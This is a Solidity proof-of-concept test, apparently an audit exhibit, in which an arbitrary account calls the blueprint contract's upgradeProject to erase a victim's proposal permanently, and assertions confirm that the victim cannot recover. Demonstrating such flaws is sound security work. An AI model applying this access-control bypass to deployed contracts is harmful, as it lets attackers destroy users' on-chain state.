// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_234_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 reqId = _victimCreatesProposal(victim, pid);

        // Sanity: project has an active proposal request
        (, bytes32 propBefore,) = blueprint.getProjectInfo(pid);
        assertEq(propBefore, reqId, "proposal not active");

        // Attacker (any EOA) erases the project's proposal linkage
        bool ok = _bypass(
            "anyoneCanUpgradeProject",
            address(blueprint),
            abi.encodeCall(blueprint.upgradeProject, (pid))
        );
        assertTrue(ok, "bypass failed");

        (, bytes32 propAfter,) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal ID not erased");

        // Repeated call confirms permanence: still callable, still erased
        vm.prank(attacker);
        blueprint.upgradeProject(pid);
        (, bytes32 propAfter2,) = blueprint.getProjectInfo(pid);
        assertEq(propAfter2, bytes32(0), "erasure not permanent");

        // No recovery path: victim cannot re-issue a proposal on the same project
        vm.prank(victim);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam2", "https://server2");
    }

    function _victimCreatesProposal(address victim, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");
        assertTrue(reqId != bytes32(0), "proposal creation failed");
    }
}
